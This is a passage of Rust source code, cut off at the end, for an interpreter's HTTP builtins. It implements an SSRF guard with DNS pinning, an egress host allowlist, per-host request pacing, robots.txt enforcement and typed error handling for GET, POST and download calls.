/// Whether SSRF protection is disabled via env var (Наряд №130 БЛОК 2).
fn ssrf_guard_enabled() -> bool {
    !std::env::var("METALOGOS_HTTP_ALLOW_PRIVATE")
        .map(|v| v == "1" || v.to_lowercase() == "true")
        .unwrap_or(false)
}

/// SSRF guard: resolve DNS, check all resolved IPs, return pinned addresses.
///
/// Returns a list of `(domain, SocketAddr)` pairs that should be passed to
/// `reqwest::ClientBuilder::resolve()` to **pin** the resolution and prevent
/// DNS rebinding (TOCTOU between check and actual connection).
///
/// Returns `Ok(vec![])` when SSRF guard is disabled via env var
/// (no resolves needed — reqwest uses default DNS).
pub fn check_url_ssrf(url: &str) -> Result<Vec<(String, std::net::SocketAddr)>, String> {
    // Opt-out: local dev / internal integrations
    if !ssrf_guard_enabled() {
        return Ok(vec![]);
    }

    // Parse URL to extract host and port
    let parsed = reqwest::Url::parse(url)
        .map_err(|e| format!("SSRF guard: invalid URL '{}': {}", url, e))?;

    let host = parsed
        .host_str()
        .ok_or_else(|| format!("SSRF guard: URL '{}' has no host", url))?;
    let port = parsed.port_or_known_default().unwrap_or(80);

    // Resolve DNS for the host — get ALL addresses
    let socket_addrs: Vec<std::net::SocketAddr> = (host, port)
        .to_socket_addrs()
        .map_err(|e| format!("SSRF guard: DNS resolution failed for '{}': {}", host, e))?
        .collect();

    if socket_addrs.is_empty() {
        return Err(format!(
            "SSRF guard: DNS resolution returned no addresses for '{}'",
            host
        ));
    }

    // Check ALL resolved addresses — if any is blocked, reject the request
    for addr in &socket_addrs {
        if is_blocked_address(&addr.ip()) {
            return Err(format!(
                "SSRF guard: URL '{}' resolves to {} which is a private/loopback/link-local \
                 or otherwise reserved address — outgoing requests to internal networks \
                 are blocked. Set METALOGOS_HTTP_ALLOW_PRIVATE=1 to disable this protection.",
                url,
                addr.ip()
            ));
        }
    }

    // Return pinned addresses for reqwest .resolve() to prevent DNS rebinding
    Ok(socket_addrs
        .into_iter()
        .map(|sa| (host.to_string(), sa))
        .collect())
}

/// Apply SSRF guard resolves to a reqwest ClientBuilder.
/// Pins DNS resolution to prevent TOCTOU / DNS rebinding.
fn apply_ssrf_resolves(
    builder: reqwest::blocking::ClientBuilder,
    url: &str,
) -> Result<reqwest::blocking::ClientBuilder, String> {
    let resolves = check_url_ssrf(url)?;
    let mut builder = builder;
    for (domain, addr) in resolves {
        builder = builder.resolve(&domain, addr);
    }
    Ok(builder)
}

// ── Наряд N4 (gh#1213, PE-1): the outgoing-HTTP hardening ────────────────
//
// Four knobs, read at CALL time (the ssrf_guard_enabled() convention —
// an env var is process-global, tests set/remove under the env mutex):
//
//   METALOGOS_HTTP_ALLOW_HOSTS   — the egress host allowlist (comma list,
//                                  `*.sub.tld` wildcards, case-insensitive,
//                                  whitespace-tolerant). UNSET/empty = the
//                                  gate is off (backward compatible — the
//                                  SSRF guard still covers private ranges).
//                                  Refused BEFORE any DNS/connect, typed
//                                  [HTTP_HOST_NOT_ALLOWED].
//   METALOGOS_HTTP_USER_AGENT    — the UA override; the default is
//                                  `Metalogos/<version>`. An explicit
//                                  caller `User-Agent` header (any case)
//                                  wins over both.
//   METALOGOS_HTTP_MIN_INTERVAL_MS — the minimal interval between
//                                  requests to the SAME host (per-host
//                                  bookkeeping; different hosts never
//                                  wait on each other). Default 0.
//   the `{robots: true}` option  — fetch robots.txt once per host, cache
//                                  24 h, enforce the Disallow rules
//                                  (longest-match). Wired into the FETCH
//                                  builtins (http_get / http_download):
//                                  robots.txt governs retrieval; a POST
//                                  is an action, not a crawl.
//
// THE REDIRECT STORY: №261 pins `Policy::none()` on all four egress
// builtins — reqwest never auto-follows a 3xx, the body comes back and
// the decision is the program's. Each hop a program chooses to make is a
// NEW builtin call, so the allowlist gate below runs on EVERY redirect
// hop by construction (the №261 SSRF-pin-per-hop argument, replayed for
// the allowlist). If auto-following is ever introduced, the gate MUST
// move into the redirect policy closure — the per-hop contract is the
// invariant, not the call-top placement.

/// N4: the pure allowlist matcher — `true` when `host` is covered by the
/// comma-separated `allowlist`. Exposed for the contract tests (the env
/// layer on top reads the variable and calls this).
///
/// Matching rules:
///   * entries are trimmed, lowercased, empty tokens skipped;
///   * `example.by` matches the host `example.by` exactly (never
///     `notexample.by` — the dot anchors the suffix);
///   * `*.example.by` covers subdomains — one label or more
///     (`a.example.by`, `a.b.example.by`), NOT the apex `example.by`
///     itself, NOT a lookalike `notexample.by`;
///   * the comparison is case-insensitive (DNS names are).
pub fn host_allowed(host: &str, allowlist: &str) -> bool {
    let host = host.to_ascii_lowercase();
    allowlist.split(',').any(|entry| {
        let entry = entry.trim().to_ascii_lowercase();
        if entry.is_empty() {
            return false;
        }
        if let Some(suffix) = entry.strip_prefix("*.") {
            // `*.example.by`: the host must end with `.example.by` —
            // the dot anchor refuses both the apex and the lookalike.
            host.ends_with(&format!(".{suffix}"))
        } else {
            host == entry
        }
    })
}

/// N4: the env-driven allowlist gate over [`host_allowed`]. Returns a
/// typed [HTTP_HOST_NOT_ALLOWED] refusal naming the host and the knob.
/// Placement: the TOP of every egress builtin, BEFORE the SSRF resolve —
/// a disallowed request must not even pay for a DNS lookup.
pub fn check_url_host_allowed(url: &str, fn_name: &str) -> Result<(), String> {
    let allowlist = match std::env::var("METALOGOS_HTTP_ALLOW_HOSTS") {
        Ok(v) if !v.trim().is_empty() => v,
        // Unset/empty = the gate is off.
        _ => return Ok(()),
    };
    let host = reqwest::Url::parse(url)
        .ok()
        .and_then(|u| u.host_str().map(|h| h.to_string()))
        // A URL without a parseable host is not an allowlist concern —
        // the downstream URL handling / SSRF guard own that refusal.
        .unwrap_or_default();
    if host.is_empty() || host_allowed(&host, &allowlist) {
        return Ok(());
    }
    Err(crate::interpreter::values::coded_error(
        crate::interpreter::values::CODE_HTTP_HOST_NOT_ALLOWED,
        format!(
            "{}: host '{}' is not in METALOGOS_HTTP_ALLOW_HOSTS — the request was refused \
             before any DNS lookup or connection",
            fn_name, host
        ),
    ))
}

/// N4: the pacing bucket — the URL authority WITHOUT the scheme
/// (`host:port`, the effective port when absent). Two ports on one
/// machine are two endpoints with their own politeness debt; one origin
/// (http and https alike count by their effective port) shares it.
fn url_pace_key(url: &str) -> String {
    match reqwest::Url::parse(url) {
        Ok(u) => {
            let host = u.host_str().unwrap_or_default().to_ascii_lowercase();
            if host.is_empty() {
                return String::new();
            }
            format!("{}:{}", host, u.port_or_known_default().unwrap_or(80))
        }
        Err(_) => String::new(),
    }
}

/// N4: the effective User-Agent — `METALOGOS_HTTP_USER_AGENT` when set
/// (non-empty), else the default `Metalogos/<version>`.
fn http_user_agent() -> String {
    if let Ok(v) = std::env::var("METALOGOS_HTTP_USER_AGENT") {
        if !v.trim().is_empty() {
            return v;
        }
    }
    format!("Metalogos/{}", env!("CARGO_PKG_VERSION"))
}

/// N4: inject the effective User-Agent unless the caller already set one
/// (any-case compare — HTTP header names are case-insensitive).
fn apply_user_agent(
    extra_headers: &[(String, String)],
    req: reqwest::blocking::RequestBuilder,
) -> reqwest::blocking::RequestBuilder {
    let caller_set = extra_headers
        .iter()
        .any(|(k, _)| k.eq_ignore_ascii_case("user-agent"));
    if !caller_set {
        return req.header("User-Agent", http_user_agent());
    }
    req
}

/// N4: the per-host last-request bookkeeping (shared by TW and VM — both
/// lanes call the same builtin bodies, so one static serves both).
fn last_request_per_host(
) -> &'static std::sync::Mutex<std::collections::HashMap<String, std::time::Instant>> {
    static MAP: std::sync::OnceLock<
        std::sync::Mutex<std::collections::HashMap<String, std::time::Instant>>,
    > = std::sync::OnceLock::new();
    MAP.get_or_init(|| std::sync::Mutex::new(std::collections::HashMap::new()))
}

/// N4: `METALOGOS_HTTP_MIN_INTERVAL_MS` — 0/unset/invalid means no delay.
fn min_interval() -> std::time::Duration {
    std::env::var("METALOGOS_HTTP_MIN_INTERVAL_MS")
        .ok()
        .and_then(|v| v.trim().parse::<u64>().ok())
        .map(std::time::Duration::from_millis)
        .unwrap_or_default()
}

/// N4: the per-host pacing gate — blocks (sleeps) until the minimal
/// interval since the LAST request to this host has elapsed, then stamps
/// `now`. Call it immediately before `send()` so the bookkeeping covers
/// the whole request, not its construction.
fn respect_min_interval(pace_key: &str) {
    let interval = min_interval();
    if interval.is_zero() || pace_key.is_empty() {
        return;
    }
    let key = pace_key.to_ascii_lowercase();
    let mut map = last_request_per_host()
        .lock()
        .unwrap_or_else(|e| e.into_inner());
    let wait_until = map
        .get(&key)
        .map(|last| *last + interval)
        .unwrap_or_else(std::time::Instant::now);
    let now = std::time::Instant::now();
    if wait_until > now {
        std::thread::sleep(wait_until - now);
    }
    map.insert(key, std::time::Instant::now());
}

// ── N4: robots.txt — the crawl-politeness gate ────────────────────────

/// N4: the robots cache TTL — 24 hours, the issue's number, pinned by
/// the contract test.
pub static ROBOTS_TTL: std::time::Duration = std::time::Duration::from_secs(24 * 60 * 60);

/// N4: the minimal robots.txt ruleset — the `User-agent: *` group with
/// its `Allow:`/`Disallow:` prefix rules. Deliberately minimal (the
/// issue's scope): no `*`/`$` inside rule paths, no per-agent matching,
/// no Crawl-delay. The evaluation is the RFC 9309 longest-match: the
/// longest matching prefix wins; a tie goes to Allow; no match allows.
/// A MISSING robots file (404 / unreachable) fails OPEN — no file, no
/// crawl ban (the standard crawler posture).
pub struct RobotsRules {
    rules: Vec<(bool /* allow */, String /* prefix */)>,
}

impl RobotsRules {
    /// Parse the robots.txt text. Only the `User-agent: *` group is
    /// considered (Metalogos is a generic agent); keys are
    /// case-insensitive; `#` comments are stripped; an empty `Disallow:`
    /// value is the explicit allow-all and contributes no rule.
    pub fn parse(text: &str) -> RobotsRules {
        let mut rules: Vec<(bool, String)> = Vec::new();
        let mut in_star_group = false;
        let mut saw_star_group = false;
        for raw in text.lines() {
            let line = raw.split('#').next().unwrap_or("").trim();
            if line.is_empty() {
                continue;
            }
            let Some((key, value)) = line.split_once(':') else {
                continue;
            };
            let key = key.trim().to_ascii_lowercase();
            let value = value.trim();
            match key.as_str() {
                "user-agent" => {
                    // A new group starts at every user-agent line; only
                    // the `*` group's rules are kept.
                    if in_star_group {
                        in_star_group = false;
                    }
                    if value == "*" && !saw_star_group {
                        in_star_group = true;
                        saw_star_group = true;
                    }
                }
                "allow" | "disallow" if in_star_group => {
                    if value.is_empty() {
                        // Empty Disallow = allow-all (RFC 9309 §2.3.3);
                        // no rule to record either way.
                        continue;
                    }
                    rules.push((key == "allow", value.to_string()));
                }
                _ => {}
            }
        }
        RobotsRules { rules }
    }

    /// The longest-match verdict for a request path (the URL path +
    /// query, as robots rules match against it).
    pub fn allows(&self, path: &str) -> bool {
        let mut best: Option<(usize, bool)> = None;
        for (allow, prefix) in &self.rules {
            if path.starts_with(prefix.as_str()) {
                let len = prefix.len();
                match best {
                    // A tie goes to Allow (RFC 9309 §2.3.4).
                    Some((blen, _)) if blen > len => {}
                    _ => best = Some((len, *allow)),
                }
            }
        }
        match best {
            Some((_, allow)) => allow,
            None => true,
        }
    }
}

/// N4: the robots cache — one fetch per host serves 24 h of calls.
fn robots_cache(
) -> &'static std::sync::Mutex<std::collections::HashMap<String, (std::time::Instant, RobotsRules)>>
{
    static CACHE: std::sync::OnceLock<
        std::sync::Mutex<std::collections::HashMap<String, (std::time::Instant, RobotsRules)>>,
    > = std::sync::OnceLock::new();
    CACHE.get_or_init(|| std::sync::Mutex::new(std::collections::HashMap::new()))
}

/// N4: the `{robots: true}` option flag — any Struct argument carrying a
/// Bool `robots` field turns it on (the same additive-Struct convention
/// the №71 retry_config parse follows; the headers loop only forwards
/// String fields, so the flag never leaks into a header).
fn parse_robots_flag(args: &[Value]) -> bool {
    args.iter().any(|a| match a {
        Value::Struct { fields, .. } => fields
            .iter()
            .any(|(k, v)| k == "robots" && matches!(v, Value::Bool(true))),
        _ => false,
    })
}

/// N4: the robots gate for a GET-shaped fetch. Fetches (or reuses from
/// the 24 h cache) the host's robots.txt over the SAME gate stack (the
/// SSRF resolve pins the DNS; the allowlist already passed for the
/// target URL — the robots URL is the same host, so it passes the same
/// check; the min-interval paces the robots probe like any other
/// request), evaluates the rules for the target path, and answers the
/// typed [HTTP_ROBOTS_DENIED] refusal when the rules deny it. A
/// robots.txt that is missing (4xx) or unreachable fails OPEN — the
/// empty ruleset, cached the same way so an unreachable host is not
/// re-probed on every call.
fn enforce_robots(url: &str, fn_name: &str) -> Result<(), String> {
    let parsed = reqwest::Url::parse(url)
        .map_err(|e| format!("{}: invalid URL '{}': {}", fn_name, url, e))?;
    let host = parsed
        .host_str()
        .ok_or_else(|| format!("{}: URL '{}' has no host", fn_name, url))?
        .to_ascii_lowercase();
    let port = parsed.port_or_known_default().unwrap_or(80);
    let path_with_query = match parsed.query() {
        Some(q) => format!("{}?{}", parsed.path(), q),
        None => parsed.path().to_string(),
    };

    let cache_key = format!("{}://{}:{}", parsed.scheme(), host, port);

    // Fast path: a fresh cached ruleset answers without any I/O.
    {
        let cache = robots_cache().lock().unwrap_or_else(|e| e.into_inner());
        if let Some((fetched_at, rules)) = cache.get(&cache_key) {
            if fetched_at.elapsed() < ROBOTS_TTL {
                return robots_verdict(fn_name, &path_with_query, rules.allows(&path_with_query));
            }
        }
    }

    // Slow path: one polite probe per TTL. The fetch does NOT hold the
    // cache lock (two concurrent first-calls may both probe — benign).
    respect_min_interval(&format!("{}:{}", host, port));
    let robots_url = format!("{}://{}:{}/robots.txt", parsed.scheme(), host, port);
    let rules =
        fetch_robots_rules(&robots_url).unwrap_or_else(|| RobotsRules { rules: Vec::new() });
    let verdict = rules.allows(&path_with_query);
    robots_cache()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .insert(cache_key, (std::time::Instant::now(), rules));
    robots_verdict(fn_name, &path_with_query, verdict)
}

/// N4: the robots fetch — 10 s deadline, the №261 no-follow policy, the
/// SSRF pin. `None` on ANY failure (transport / non-2xx): the caller
/// treats it as the empty ruleset (fail-open, RFC 9309 posture).
fn fetch_robots_rules(robots_url: &str) -> Option<RobotsRules> {
    let client = apply_ssrf_resolves(
        reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_secs(10))
            .redirect(reqwest::redirect::Policy::none()),
        robots_url,
    )
    .ok()?
    .build()
    .ok()?;
    let resp = client.get(robots_url).send().ok()?;
    if !resp.status().is_success() {
        return None;
    }
    Some(RobotsRules::parse(&resp.text().ok()?))
}

/// N4: the typed verdict — the refusal names the denied path so a
/// program (and the ledger) can see WHAT was denied by WHOSE rule.
fn robots_verdict(fn_name: &str, path: &str, allowed: bool) -> Result<(), String> {
    if allowed {
        return Ok(());
    }
    Err(crate::interpreter::values::coded_error(
        crate::interpreter::values::CODE_HTTP_ROBOTS_DENIED,
        format!(
            "{}: the path '{}' is denied by the host's robots.txt (the {{robots: true}} option)",
            fn_name, path
        ),
    ))
}

/// Send an HTTP POST request. Returns the response body as String.
/// Usage: http_post(url, body, content_type)
/// Usage: http_post(url, body, content_type, auth_token)        — sets Authorization: Bearer <auth_token>
/// Usage: http_post(url, body, content_type, headers_struct)    — sets headers from Struct fields
/// Наряд №12 Bug 2: Added 4th parameter for authorization headers.
/// Наряд №71: Optional trailing retry_config Struct {max_retries, base_delay}.
/// Send an HTTP POST request. №592: the per-call deadline 1..=300 s with
/// the LOUD [HTTP_TIMEOUT_RANGE] gate; the outcome taxonomy mirrors
/// http_get ([HTTP_TIMEOUT] / [HTTP_CONNECT] / [HTTP_STATUS], branchable
/// via try{}); the retry stays the caller's (№71).
pub(crate) fn builtin_http_post(args: &[Value]) -> Result<Value, String> {
    // Наряд №71: extract retry_config from last arg if present (Struct with retry fields).
    // When no retry_config provided, max_retries=0 → no retry (backward compatible).
    let (effective_args, retry_cfg) = if let Some(cfg) = parse_retry_config(args) {
        (
            if args.len() > 1 {
                &args[..args.len() - 1]
            } else {
                args
            },
            cfg,
        )
    } else {
        (
            args,
            RetryConfig {
                max_retries: 0,
                base_delay_secs: 1.0,
            },
        )
    };

    let url = match effective_args.first() {
        Some(Value::String(s)) => s.clone(),
        Some(other) => {
            return Err(format!(
                "http_post() expected String as url, got {}",
                other.type_name()
            ))
        }
        None => return Err("http_post() requires at least 1 argument (url)".to_string()),
    };

    // N4 (gh#1213): the egress allowlist gate — BEFORE any DNS/connect.
    // Per-hop by construction: №261 never auto-follows a 3xx, every hop
    // a program makes is a new builtin call with the gate on top.
    check_url_host_allowed(&url, "http_post")?;

    let body = match effective_args.get(1) {
        Some(Value::String(s)) => s.clone(),
        Some(other) => {
            return Err(format!(
                "http_post() expected String as body, got {}",
                other.type_name()
            ))
        }
        None => return Err("http_post() requires at least 2 arguments (url, body)".to_string()),
    };

    let (content_type, timeout_arg_idx) = match effective_args.get(2) {
        Some(Value::String(s)) => (s.clone(), 3),
        _ => ("application/json".to_string(), 2),
    };

    // №592: the loud range gate replaces the silent clamp
    let timeout_secs = match effective_args.get(timeout_arg_idx) {
        Some(Value::Float(f)) => validated_timeout_secs("http_post", *f)?,
        _ => 30,
    };

    // №874 (ADR-0207 §2.5): the fail-closed egress gate — no live
    // boundary record, no send (one record per call — the body does
    // not change across the retry attempts; the refusal journals
    // through the existing Ledger ACTION path inside the gate).
    crate::provenance::gate_emit("http_post", body.as_bytes())?;

    // Наряд №261: redirect-политика none() — reqwest по умолчанию ходит по 30x
    // (до 10 хопов) и каждый хоп резолвит DNS заново БЕЗ повторного SSRF-пина
    // (обход пина одним редиректом) плюс утечка Authorization кросс-хосту.
    // Ответ 3xx возвращается как есть — решение за программой.
    let client = apply_ssrf_resolves(
        reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_secs(timeout_secs))
            .redirect(reqwest::redirect::Policy::none()),
        &url,
    )?
    .build()
    .map_err(|e| format!("http_post(): failed to create client: {}", e))?;

    // Optional headers argument (index depends on whether content_type was provided)
    let headers_idx =
        if effective_args.len() > 2 && matches!(effective_args.get(2), Some(Value::String(_))) {
            // content_type was 3rd arg → headers are 4th
            3
        } else {
            // content_type was default → headers are 3rd
            2
        };
    // Only parse headers if the arg exists and is NOT a Float (which would be timeout)
    let mut extra_headers: Vec<(String, String)> = Vec::new();
    if let Some(headers_arg) = effective_args.get(headers_idx) {
        if !matches!(headers_arg, Value::Float(_)) {
            match headers_arg {
                Value::String(auth_token) => {
                    if !auth_token.is_empty() {
                        extra_headers.push((
                            "Authorization".to_string(),
                            format!("Bearer {}", auth_token),
                        ));
                    }
                }
                Value::Struct { fields, .. } => {
                    for (key, val) in fields {
                        if let Value::String(v) = val {
                            extra_headers.push((key.clone(), v.clone()));
                        }
                    }
                }
                _ => {}
            }
        }
    }

    // Наряд №71 — retry loop (mirrors llm.rs::RealLlm::call pattern)
    let no_retry = retry_cfg.max_retries == 0;
    let mut last_error = String::new();

    for attempt in 0..=retry_cfg.max_retries {
        if attempt > 0 {
            let delay_secs = retry_cfg.base_delay_secs * (1u32 << (attempt - 1)) as f64;
            eprintln!(
                "[http_post] retry {}/{} after {:.1}s...",
                attempt, retry_cfg.max_retries, delay_secs
            );
            std::thread::sleep(std::time::Duration::from_secs_f64(delay_secs));
        }

        let mut req = client
            .post(&url)
            .header("Content-Type", &content_type)
            .body(body.clone());
        for (k, v) in &extra_headers {
            req = req.header(k.as_str(), v.as_str());
        }
        // N4: the UA identity (the caller's explicit header wins) and
        // the per-host pacing — every send, retries included.
        req = apply_user_agent(&extra_headers, req);
        respect_min_interval(&url_pace_key(&url));

        // №592: the transport outcome is TYPED (timeout vs connection),
        // not a string sniff
        let resp = req
            .send()
            .map_err(|e| classify_transport_error("http_post", &e, timeout_secs))?;

        let status = resp.status().as_u16();
        // №592: a mid-response break is a typed [HTTP_CONNECT] failure —
        // the previous unwrap_or_default LAUNDERED it into a silent empty
        // body (the DoD row: the break must be distinguishable, not quiet)
        let resp_body = resp.text().map_err(|e| {
            crate::interpreter::values::coded_error(
                crate::interpreter::values::CODE_HTTP_CONNECT,
                format!("http_post: connection dropped mid-response: {}", e),
            )
        })?;

        // Retry on 429/rate-limit and 5xx server errors; fail immediately on other 4xx
        if status >= 400 {
            if should_retry_http(status) && !no_retry && attempt < retry_cfg.max_retries {
                last_error = format!("status {}: {}", status, resp_body);
                continue;
            }
            return Err(crate::interpreter::values::coded_error(
                crate::interpreter::values::CODE_HTTP_STATUS,
                format!("http_post() returned status {}: {}", status, resp_body),
            ));
        }

        return Ok(Value::String(resp_body));
    }

    // The retry loop only loops on STATUS errors (the transport failures
    // exit immediately), so the exhausted-retries verdict is a status
    // outcome — stamped as such.
    Err(crate::interpreter::values::coded_error(
        crate::interpreter::values::CODE_HTTP_STATUS,
        format!(
            "http_post() failed after {} retries: {}",
            retry_cfg.max_retries, last_error
        ),
    ))
}

/// №592: the validated per-call deadline — the documented 1..=300 s range
/// with a LOUD typed refusal ([HTTP_TIMEOUT_RANGE]) replacing №261's
/// silent clamp (which printed nothing and proceeded). Non-finite values
/// (NaN/inf) refuse too — not a finite number is not a deadline. Within
/// the range the value semantics are UNCHANGED (the same truncation to
/// whole seconds).
fn validated_timeout_secs(fn_name: &str, f: f64) -> Result<u64, String> {
    if !f.is_finite() || !(1.0..=300.0).contains(&f) {
        return Err(crate::interpreter::values::coded_error(
            crate::interpreter::values::CODE_HTTP_TIMEOUT_RANGE,
            format!(
                "{}: per-call timeout must be within 1..=300 seconds, got {}",
                fn_name, f
            ),
        ));
    }
    Ok(f as u64)
}

/// №592: the per-call transport outcome classifier — the deadline expiry
/// ([HTTP_TIMEOUT]) vs every other transport failure ([HTTP_CONNECT]:
/// DNS, refused, reset, AND the connection dropped mid-response). The
/// message keeps the underlying detail; the STAMP at position 0 is what
/// `try{}` branches on (№385/ADR-0169) — three distinct outcomes
/// (timeout / drop / status) instead of one unstamped string. The retry
/// policy stays the caller's (№71's retry_config is untouched — the
/// language does not hide a retry inside).
fn classify_transport_error(fn_name: &str, e: &reqwest::Error, timeout_secs: u64) -> String {
    if e.is_timeout() {
        crate::interpreter::values::coded_error(
            crate::interpreter::values::CODE_HTTP_TIMEOUT,
            format!("{}: http timeout after {}s", fn_name, timeout_secs),
        )
    } else {
        crate::interpreter::values::coded_error(
            crate::interpreter::values::CODE_HTTP_CONNECT,
            format!("{}: connection failed: {}", fn_name, e),
        )
    }
}

/// Send an HTTP GET request. Returns the response body as String.
/// Usage: http_get(url) -> String
/// Usage: http_get(url, timeout) -> String  — №261/№592: the per-call deadline, 1..=300 s, LOUD [HTTP_TIMEOUT_RANGE] outside the range
/// Usage: http_get(url, headers_struct) -> String  — sets headers from Struct fields
/// Usage: http_get(url, headers, timeout, retry_config) -> String  — Наряд №71: retry
/// №592 outcome taxonomy (branchable via try{}): [HTTP_TIMEOUT] the deadline expired; [HTTP_CONNECT] the transport failed (DNS/refused/reset/mid-response break); [HTTP_STATUS] the server answered >= 400. The retry stays the caller's (№71).
pub(crate) fn builtin_http_get(args: &[Value]) -> Result<Value, String> {
    // Наряд №71: extract retry_config from last arg if present (Struct with retry fields).
    // When no retry_config provided, max_retries=0 → no retry (backward compatible).
    let (effective_args, retry_cfg) = if let Some(cfg) = parse_retry_config(args) {
        (
            if args.len() > 1 {
                &args[..args.len() - 1]
            } else {
                args
            },
            cfg,
        )
    } else {
        (
            args,
            RetryConfig {
                max_retries: 0,
                base_delay_secs: 1.0,
            },
        )
    };

    let url = match effective_args.first() {
        Some(Value::String(s)) => s.clone(),
        Some(other) => {
            return Err(format!(
                "http_get() expected String as url, got {}",
                other.type_name()
            ))
        }
        None => return Err("http_get() requires 1 argument (url)".to_string()),
    };

    // N4 (gh#1213): the egress hardening — the allowlist gate FIRST (a
    // refused host pays no DNS lookup), then the robots.txt
    // crawl-politeness gate (GET-shaped fetch = crawl semantics).
    check_url_host_allowed(&url, "http_get")?;
    if parse_robots_flag(args) {
        enforce_robots(&url, "http_get")?;
    }

    // Наряда-26 P0-1: configurable timeout
    // http_get(url) | http_get(url, timeout) | http_get(url, headers) | http_get(url, headers, timeout)
    let (headers_arg, timeout_secs) = match effective_args.len() {
        1 => (None, 30u64),
        2 => {
            // 2nd arg could be timeout (Float) or headers (String/Struct)
            match &effective_args[1] {
                // №592: the loud range gate replaces the silent clamp
                Value::Float(f) => (None, validated_timeout_secs("http_get", *f)?),
                other => (Some(other), 30),
            }
        }
        _ => {
            // 3+ args: 2nd is headers, 3rd is timeout
            let timeout = match effective_args.get(2) {
                Some(Value::Float(f)) => validated_timeout_secs("http_get", *f)?,
                _ => 30,
            };
            (effective_args.get(1), timeout)
        }
    };

    // Наряд №261: redirect-политика none() — как у http_post (см. комментарий
    // там): редирект-хоп резолвился бы заново без повторного SSRF-пина.
    // Ответ 3xx возвращается как есть — решение за программой.
    let client = apply_ssrf_resolves(
        reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_secs(timeout_secs))
            .redirect(reqwest::redirect::Policy::none()),
        &url,
    )?
    .build()
    .map_err(|e| format!("http_get(): failed to create client: {}", e))?;

    // Extract extra headers into a Vec so we can rebuild the request on retry
    let mut extra_headers: Vec<(String, String)> = Vec::new();
    if let Some(ha) = headers_arg {
        match ha {
            Value::String(auth_token) => {
                if !auth_token.is_empty() {
                    extra_headers.push((
                        "Authorization".to_string(),
                        format!("Bearer {}", auth_token),
                    ));
                }
            }
            Value::Struct { fields, .. } => {
                for (key, val) in fields {
                    if let Value::String(v) = val {
                        extra_headers.push((key.clone(), v.clone()));
                    }
                }
            }
            _ => {}
        }
    }

    // Наряд №71 — retry loop (mirrors llm.rs::RealLlm::call pattern)
    let no_retry = retry_cfg.max_retries == 0;
    let mut last_error = String::new();

    for attempt in 0..=retry_cfg.max_retries {
        if attempt > 0 {
            let delay_secs = retry_cfg.base_delay_secs * (1u32 << (attempt - 1)) as f64;
            eprintln!(
                "[http_get] retry {}/{} after {:.1}s...",
                attempt, retry_cfg.max_retries, delay_secs
            );
            std::thread::sleep(std::time::Duration::from_secs_f64(delay_secs));
        }

        let mut req = client.get(&url);
        for (k, v) in &extra_headers {
            req = req.header(k.as_str(), v.as_str());
        }
        // N4: the UA identity (the caller's explicit header wins) and
        // the per-host pacing — every send, retries included.
        req = apply_user_agent(&extra_headers, req);
        respect_min_interval(&url_pace_key(&url));

        // №592: the transport outcome is TYPED (timeout vs connection),
        // not a string sniff
        let resp = req
            .send()
            .map_err(|e| classify_transport_error("http_get", &e, timeout_secs))?;

        let status = resp.status().as_u16();
        // №592: a mid-response break is a typed [HTTP_CONNECT] failure —
        // the previous unwrap_or_default LAUNDERED it into a silent empty
        // body (the DoD row: the break must be distinguishable, not quiet)
        let resp_body = resp.text().map_err(|e| {
            crate::interpreter::values::coded_error(
                crate::interpreter::values::CODE_HTTP_CONNECT,
                format!("http_get: connection dropped mid-response: {}", e),
            )
        })?;

        // Retry on 429/rate-limit and 5xx server errors; fail immediately on other 4xx
        if status >= 400 {
            if should_retry_http(status) && !no_retry && attempt < retry_cfg.max_retries {
                last_error = format!("status {}: {}", status, resp_body);
                continue;
            }
            return Err(crate::interpreter::values::coded_error(
                crate::interpreter::values::CODE_HTTP_STATUS,
                format!("http_get() returned status {}: {}", status, resp_body),
            ));
        }

        // №873 (ADR-0207 §2.2): the INGRESS boundary record — the
        // response body entered the program through the network
        // channel. Record failure is loud stderr but never flips the
        // outcome (the №393 posture; №874 owns the fail-closed flip).
        if let Err(pe) = crate::provenance::ingest("http_get", resp_body.as_bytes()) {
            eprintln!("[PROVENANCE] http_get: the ingress record failed: {pe}");
        }
        return Ok(Value::String(resp_body));
    }

    // The retry loop only loops on STATUS errors (the transport failures
    // exit immediately), so the exhausted-retries verdict is a status
    // outcome — stamped as such.
    Err(crate::interpreter::values::coded_error(
        crate::interpreter::values::CODE_HTTP_STATUS,
        format!(
            "http_get() failed after {} retries: {}",
            retry_cfg.max_retries, last_error
        ),
    ))
}

/// `http_download(url, dest_path)` → Bool
/// `http_download(url, dest_path, headers)` → Bool
///
/// Downloads a binary file from `url` and writes it to `dest_path`.
/// Returns `true` on success, `false` on any failure (network error,
/// HTTP 4xx/5xx, write error). №475: the filesystem POLICY refusals
/// (sandbox violation, the deny-list, the serve containment) are LOUD
/// interpreter errors — a policy refusal is a signal, not an
/// environmental miss (the same parity the №261 SSRF gate set).
///
/// Soft-failure semantics mirror `write_file` — the interpreter never
/// propagates the binary bytes through `Value`. The `.mlog` code only
/// receives a `Bool` and reads the file back via `read_file`/etc.
///
/// Sandbox: reuses `sandbox_path_ex` from `io.rs` (Наряд №131) — same protection against
/// absolute paths, `..`-traversal, and symlink escapes as `write_file`.
///
/// Client/timeout: same `reqwest::blocking::Client` builder pattern as
/// `http_get`, fixed 30s timeout (downloads are expected to be small —
/// Telegram voice/photo files; for large files, add a `timeout` arg
/// later if needed).
///
/// SSRF: since НАРЯД №261 the URL goes through `apply_ssrf_resolves`
/// like http_get/http_post/http_post_multipart (it used to build its own
/// client and bypass the gate). A gate refusal — private/loopback/blocked
/// range without `METALOGOS_HTTP_ALLOW_PRIVATE=1` — is a LOUD error
/// (policy refusal, parity with http_get); network/write failures keep
/// the soft `Ok(false)` contract. Redirects are NOT followed
/// (`Policy::none`) — a 3xx body is written to the file as-is.
///
/// Headers: optional 3rd arg, same shape as `http_get`:
///   - `Value::String` → treated as a Bearer token (`Authorization: Bearer <s>`)
///   - `Value::Struct` → each String field becomes a header
///
/// Наряд №76 (P1, 2026-08-14).
pub(crate) fn builtin_http_download(args: &[Value]) -> Result<Value, String> {
    let url = expect_string_arg("http_download", args, 0)?;
    let dest = expect_string_arg("http_download", args, 1)?;

    // N4 (gh#1213): the egress hardening — the allowlist gate FIRST (a
    // refused host pays no DNS lookup), then the robots.txt
    // crawl-politeness gate (a download is a GET-shaped fetch). Both
    // refusals are LOUD — the policy-refusal parity with the №261 SSRF
    // gate below: a policy refusal is a signal, not an environmental
